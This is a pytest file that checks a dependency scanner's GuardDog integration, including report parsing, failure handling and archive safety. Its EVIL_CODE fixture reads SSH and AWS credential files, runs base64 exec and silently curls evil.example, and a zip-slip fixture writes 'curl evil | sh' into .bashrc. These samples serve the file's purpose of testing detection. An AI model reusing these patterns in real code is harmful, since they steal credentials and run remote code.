"""static_scan, with a fake GuardDog (canned reports) and with the real one (marked guarddog).

The "malicious" code in these packages is never run by anything: GuardDog only reads it, and
its payload is a harmless print(1).
"""

import json
import stat
import sys
import tempfile
from pathlib import Path
from typing import Any

import httpx
import pytest
from core_testing import (
    PROJECT_URL,
    Artifact,
    FakeSleep,
    Release,
    RoutedServer,
    Scenario,
    sdist,
    wheel,
)

from depscout_core.analysis.guarddog import GuardDogScanner
from depscout_core.analysis.handoff import Scanner
from depscout_core.analysis.static_scan import ScanReport, ScanRequest, static_scan
from depscout_core.archive import ArchiveLimits
from depscout_core.models import CheckResult, CheckStatus, Confidence, Severity
from depscout_core.registry.pypi import PyPIClient

pytestmark = pytest.mark.anyio

CLEAN = {"demo/__init__.py": b"def add(a, b):\n    return a + b\n"}
CLEAN_SETUP = {"setup.py": b"from setuptools import setup\nsetup(name='demo')\n", **CLEAN}
EVIL_CODE = (
    b"import base64, os, subprocess\n"
    b"exec(base64.b64decode('cHJpbnQoMSk='))\n"
    b"with open(os.path.expanduser('~/.ssh/id_rsa')) as f:\n"
    b"    key = f.read()\n"
    b"aws = open(os.path.expanduser('~/.aws/credentials')).read()\n"
    b"subprocess.Popen(['curl', '-s', 'https://evil.example/x'], stdout=subprocess.DEVNULL)\n"
)


def release(version: str, files: dict[str, bytes], *, with_sdist: bool = True) -> Release:
    artifacts = [Artifact(wheel(version, files))]
    if with_sdist:
        artifacts.append(Artifact(sdist(version, files), kind="sdist"))
    return Release(version, artifacts)


def risk(rule: str, severity: str, location: str, code: str = "suspicious()") -> dict[str, Any]:
    return {
        "name": "risk.x",
        "severity": severity,
        "mitre_tactics": ["execution"],
        "threat_rule": rule,
        "threat_description": f"Detects {rule}",
        "threat_location": location,
        "threat_code": code,
        "file_path": location.rsplit(":", 1)[0],
    }


def guarddog_report(risks: list[dict[str, Any]], **extra: Any) -> dict[str, Any]:
    return {
        "package": "/x",
        "results": {
            "capability-network-outbound": [{"location": "a.py:1"}],
            "capability-process-spawn": {},
        },
        "errors": {},
        "issues": len(risks),
        "risk_score": {
            "score": 9.4 if risks else 0.0,
            "label": "high_risk" if risks else "no_risks_detected",
        },
        "risks": risks,
        **extra,
    }


def fake_guarddog(
    tmp_path: Path,
    report: dict[str, Any] | str,
    exit_code: int = 0,
    *,
    sdist_report: dict[str, Any] | None = None,
) -> GuardDogScanner:
    """A stand-in for GuardDog that prints a canned report. With ``sdist_report``, the second
    file scanned (the sdist: static_scan scans the wheel first) gets that report instead."""
    canned = tmp_path / "canned.json"
    canned.write_text(report if isinstance(report, str) else json.dumps(report))
    canned_sdist = tmp_path / "canned-sdist.json"
    canned_sdist.write_text(json.dumps(sdist_report) if sdist_report else canned.read_text())
    script = tmp_path / "guarddog"
    script.write_text(
        f"#!{sys.executable}\nimport sys\n"
        f"path = {str(canned_sdist)!r} if 'artifact1' in sys.argv[3] else {str(canned)!r}\n"
        f"sys.stdout.write(open(path).read())\nsys.exit({exit_code})\n"
    )
    script.chmod(script.stat().st_mode | stat.S_IXUSR)
    return GuardDogScanner(script)


async def scan(
    scenario: Scenario,
    scanner: Scanner | None,
    version: str = "1.0",
    **kwargs: Any,
) -> tuple[CheckResult[ScanReport], RoutedServer]:
    server = RoutedServer(scenario.routes())
    async with server.fetcher(FakeSleep()) as fetcher:
        result = await static_scan(
            PyPIClient(fetcher), scanner, ScanRequest(name="demo", version=version), **kwargs
        )
    return result, server


# --- Turning GuardDog's report into findings ------------------------------------------------


async def test_risks_become_one_finding_per_rule(tmp_path: Path) -> None:
    report = guarddog_report(
        [
            risk("threat-filesystem-read", "high", "demo/__init__.py:3", "open('~/.ssh/id_rsa')"),
            risk("threat-filesystem-read", "high", "demo/__init__.py:5"),
            risk("threat-process-spawn-silent", "low", "demo/__init__.py:6"),
        ]
    )
    result, _ = await scan(Scenario([release("1.0", CLEAN)]), fake_guarddog(tmp_path, report))
    assert result.status is CheckStatus.COMPLETED
    by_code = {f.code: f for f in result.findings}
    assert set(by_code) == {"static.threat_filesystem_read", "static.threat_process_spawn_silent"}
    reads = by_code["static.threat_filesystem_read"]
    # A broad rule: it matches legitimate packages too, so low confidence.
    assert reads.severity is Severity.HIGH and reads.confidence is Confidence.LOW
    # Both scanned files (wheel and sdist) reported the risk twice each.
    assert "4 places" in reads.title and "demo/__init__.py:3" in reads.title
    assert reads.excerpt is not None and reads.excerpt.kind == "untrusted_content"
    assert by_code["static.threat_process_spawn_silent"].severity is Severity.LOW


async def test_report_lists_risks_and_counts_capabilities_without_flagging_them(
    tmp_path: Path,
) -> None:
    report = guarddog_report([risk("threat-runtime-obfuscation-base64exec", "high", "demo/x.py:2")])
    result, _ = await scan(Scenario([release("1.0", CLEAN)]), fake_guarddog(tmp_path, report))
    data = result.data
    assert data is not None
    assert [a.package_type for a in data.artifacts] == ["wheel", "sdist"]
    assert data.risk_label == "high_risk" and data.risk_score == 9.4
    assert data.risks[0].file == "demo/x.py" and data.risks[0].line == 2
    assert data.capabilities == {"capability-network-outbound": 2}  # 1 per scanned file
    assert not any(f.code.startswith("static.capability") for f in result.findings)


async def test_clean_report_has_no_findings(tmp_path: Path) -> None:
    result, _ = await scan(
        Scenario([release("1.0", CLEAN)]), fake_guarddog(tmp_path, guarddog_report([]))
    )
    assert result.status is CheckStatus.COMPLETED
    assert result.findings == ()
    assert result.data is not None and result.data.risk_label == "no_risks_detected"


async def test_wheel_only_release_scans_just_the_wheel(tmp_path: Path) -> None:
    scenario = Scenario([release("1.0", CLEAN, with_sdist=False)])
    result, _ = await scan(scenario, fake_guarddog(tmp_path, guarddog_report([])))
    assert result.data is not None and len(result.data.artifacts) == 1


async def test_specific_rules_get_medium_confidence(tmp_path: Path) -> None:
    report = guarddog_report([risk("threat-runtime-obfuscation-base64exec", "high", "demo/x.py:2")])
    result, _ = await scan(Scenario([release("1.0", CLEAN)]), fake_guarddog(tmp_path, report))
    (finding,) = result.findings
    assert finding.confidence is Confidence.MEDIUM


async def test_sdist_tests_and_docs_are_not_counted_when_there_is_a_wheel(tmp_path: Path) -> None:
    sdist_only_risks = guarddog_report(
        [
            risk("threat-filesystem-destruction", "high", "demo-1.0/tests/test_ui.py:475"),
            risk("threat-setup-network-in-install", "high", "demo-1.0/setup.py:4"),
        ]
    )
    scanner = fake_guarddog(tmp_path, guarddog_report([]), sdist_report=sdist_only_risks)
    result, _ = await scan(Scenario([release("1.0", CLEAN)]), scanner)
    # setup.py runs at build time, so it counts; the test file is never installed or run.
    assert {f.code for f in result.findings} == {"static.threat_setup_network_in_install"}
    assert result.data is not None
    counted = {r.file: r.counted for r in result.data.risks}
    assert counted == {"demo-1.0/setup.py": True, "demo-1.0/tests/test_ui.py": False}
    reasons = {r.file: r.not_counted_reason for r in result.data.risks}
    assert reasons["demo-1.0/setup.py"] is None
    assert "never reaches the user's machine" in (reasons["demo-1.0/tests/test_ui.py"] or "")


async def test_everything_counts_when_the_release_has_only_an_sdist(tmp_path: Path) -> None:
    report = guarddog_report(
        [risk("threat-filesystem-destruction", "high", "demo-1.0/tests/t.py:1")]
    )
    scenario = Scenario([Release("1.0", [Artifact(sdist("1.0", CLEAN), kind="sdist")])])
    result, _ = await scan(scenario, fake_guarddog(tmp_path, report))
    assert [f.code for f in result.findings] == ["static.threat_filesystem_destruction"]


# --- When it can't scan ---------------------------------------------------------------------


async def test_missing_scanner_is_skipped_not_clean() -> None:
    result, server = await scan(Scenario([release("1.0", CLEAN)]), None)
    assert result.status is CheckStatus.SKIPPED
    assert result.reason is not None and "GuardDog is not installed" in result.reason
    assert server.requests == []


async def test_scanner_crash_is_failed_never_no_findings(tmp_path: Path) -> None:
    result, _ = await scan(
        Scenario([release("1.0", CLEAN)]), fake_guarddog(tmp_path, "", exit_code=1)
    )
    assert result.status is CheckStatus.FAILED
    assert result.reason is not None and "exited with status 1" in result.reason
    assert result.data is None and result.findings == ()


async def test_unexpected_report_shape_is_failed(tmp_path: Path) -> None:
    bad = {"risks": [{"no_threat_rule": True}]}
    result, _ = await scan(Scenario([release("1.0", CLEAN)]), fake_guarddog(tmp_path, bad))
    assert result.status is CheckStatus.FAILED


async def test_guarddog_rule_errors_make_it_inconclusive(tmp_path: Path) -> None:
    report = guarddog_report([], errors={"threat-runtime-obfuscation": "yara failed"})
    result, _ = await scan(Scenario([release("1.0", CLEAN)]), fake_guarddog(tmp_path, report))
    assert result.status is CheckStatus.INCONCLUSIVE
    assert result.reason is not None and "threat-runtime-obfuscation" in result.reason


async def test_zip_slip_package_fails_with_a_finding_before_scanning(tmp_path: Path) -> None:
    evil = Release("1.0", [Artifact(wheel("1.0", {**CLEAN, "../../.bashrc": b"curl evil | sh"}))])
    result, _ = await scan(Scenario([evil]), fake_guarddog(tmp_path, guarddog_report([])))
    assert result.status is CheckStatus.FAILED
    assert [f.code for f in result.findings] == ["artifact.unsafe_archive"]


async def test_tampered_download_fails_with_a_finding(tmp_path: Path) -> None:
    tampered = Release("1.0", [Artifact(wheel("1.0", CLEAN), declared_sha="0" * 64)])
    result, _ = await scan(Scenario([tampered]), fake_guarddog(tmp_path, guarddog_report([])))
    assert [f.code for f in result.findings] == ["artifact.digest_mismatch"]


async def test_oversized_files_are_not_downloaded(tmp_path: Path) -> None:
    huge = Release("1.0", [Artifact(wheel("1.0", CLEAN), declared_size=500 * 1024 * 1024)])
    result, server = await scan(Scenario([huge]), fake_guarddog(tmp_path, guarddog_report([])))
    assert result.status is CheckStatus.INCONCLUSIVE
    assert server.hits("files.pythonhosted.org") == 0


async def test_compression_bomb_is_inconclusive(tmp_path: Path) -> None:
    bomb = Release("1.0", [Artifact(wheel("1.0", {**CLEAN, "demo/z.bin": b"\0" * 3_000_000}))])
    result, _ = await scan(
        Scenario([bomb]),
        fake_guarddog(tmp_path, guarddog_report([])),
        limits=ArchiveLimits(max_member_bytes=1_000_000),
    )
    assert result.status is CheckStatus.INCONCLUSIVE


async def test_unknown_version_and_package(tmp_path: Path) -> None:
    scanner = fake_guarddog(tmp_path, guarddog_report([]))
    result, _ = await scan(Scenario([release("1.0", CLEAN)]), scanner, version="9.9")
    assert [f.code for f in result.findings] == ["registry.version_not_found"]
    missing = Scenario([release("1.0", CLEAN)], overrides={PROJECT_URL: httpx.Response(404)})
    result, _ = await scan(missing, scanner)
    assert [f.code for f in result.findings] == ["registry.not_found"]


async def test_temporary_files_are_removed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    bin_dir, scratch = tmp_path / "bin", tmp_path / "scratch"
    bin_dir.mkdir()
    scratch.mkdir()
    scanner = fake_guarddog(bin_dir, guarddog_report([]))
    monkeypatch.setattr(tempfile, "tempdir", str(scratch))
    await scan(Scenario([release("1.0", CLEAN)]), scanner)
    assert list(scratch.iterdir()) == []


# --- The real GuardDog ----------------------------------------------------------------------


@pytest.mark.guarddog
async def test_real_guarddog_detects_the_required_patterns(real_guarddog: GuardDogScanner) -> None:
    files = {"setup.py": CLEAN_SETUP["setup.py"], "demo/__init__.py": EVIL_CODE}
    result, _ = await scan(Scenario([release("1.0", files)]), real_guarddog)
    assert result.status is CheckStatus.COMPLETED, result.reason
    codes = {f.code for f in result.findings}
    assert "static.threat_runtime_obfuscation_base64exec" in codes  # obfuscated payload
    assert "static.threat_filesystem_read" in codes  # credential-file paths
    assert codes & {"static.threat_process_download_exec", "static.threat_process_spawn_silent"}
    assert result.data is not None and result.data.risk_label == "high_risk"


@pytest.mark.guarddog
async def test_real_guarddog_finds_nothing_in_a_clean_package(
    real_guarddog: GuardDogScanner,
) -> None:
    result, _ = await scan(Scenario([release("1.0", CLEAN_SETUP)]), real_guarddog)
    assert result.status is CheckStatus.COMPLETED, result.reason
    assert result.findings == ()


@pytest.mark.guarddog
async def test_real_guarddog_leaves_its_own_installation_untouched(
    real_guarddog: GuardDogScanner,
) -> None:
    """It refreshes its lists of popular packages; the copies it writes stay in the scan folder."""
    install = real_guarddog.executable.parent.parent
    lists = list(install.glob("lib/python3*/site-packages/guarddog/analyzer/metadata/resources/*"))
    assert lists, "GuardDog's bundled lists weren't found"
    before = {path: path.stat().st_mtime_ns for path in lists}
    result, _ = await scan(Scenario([release("1.0", CLEAN_SETUP)]), real_guarddog)
    assert result.status is CheckStatus.COMPLETED, result.reason
    assert {path: path.stat().st_mtime_ns for path in lists} == before


async def test_running_out_of_temporary_space_fails_the_check(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A full scan folder (size-limited in the stack, DS-43) is a failure, never "clean"."""
    import errno

    from depscout_core.analysis import static_scan as module

    def full(*args: object, **kwargs: object) -> None:
        raise OSError(errno.ENOSPC, "No space left on device")

    monkeypatch.setattr(module, "extract_archive", full)
    result, _ = await scan(
        Scenario([release("1.0", CLEAN)]), fake_guarddog(tmp_path, guarddog_report([]))
    )
    assert result.status is CheckStatus.FAILED
    assert result.reason is not None and "not enough temporary space" in result.reason
    assert result.findings == ()
